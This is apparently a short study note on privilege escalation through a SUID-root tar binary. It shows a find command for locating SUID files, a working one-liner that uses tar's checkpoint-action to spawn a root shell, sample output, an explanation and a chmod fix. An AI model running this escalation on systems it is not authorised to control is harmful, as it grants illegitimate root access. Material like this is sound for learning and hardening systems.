# SUID PrivEsc: tar

## 1. Discovery
**Command used to find the SUID bit:**
```bash
find / -perm -4000 2>/dev/null | grep tar
```

Expected output:

```text
/bin/tar
```

## 2. Exploitation
the exploit/abuse command:

```bash
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec="/bin/sh -p"
```

command output:

NO OUTPUT! SHELL SHOULD TURN ROOT:

```bash
normalwww-datashell:/$ tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec="/bin/sh -p"   <-- shell change

rootshell# whoami             <-- shell change

root

rootshell#
```

## 3. Why it works
Breaking down the command: tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec="/bin/sh -p"

+ tar -> Runs the archiving utility with SUID root privileges (EUID=0).

+ -cf /dev/null /dev/null -> Creates an archive to /dev/null from /dev/null so it completes cleanly without writing a real file.

+ --checkpoint=1 -> Enables checkpoints every 1 archive record.

+ --checkpoint-action=exec="..." -> Tells tar to execute an arbitrary command at the checkpoint. Because tar is SUID root, /bin/sh -p spawns as root with privileges preserved.

## 4. Mitigation (How to fix it)
Remove the SUID bit:

```bash
chmod u-s /bin/tar
```
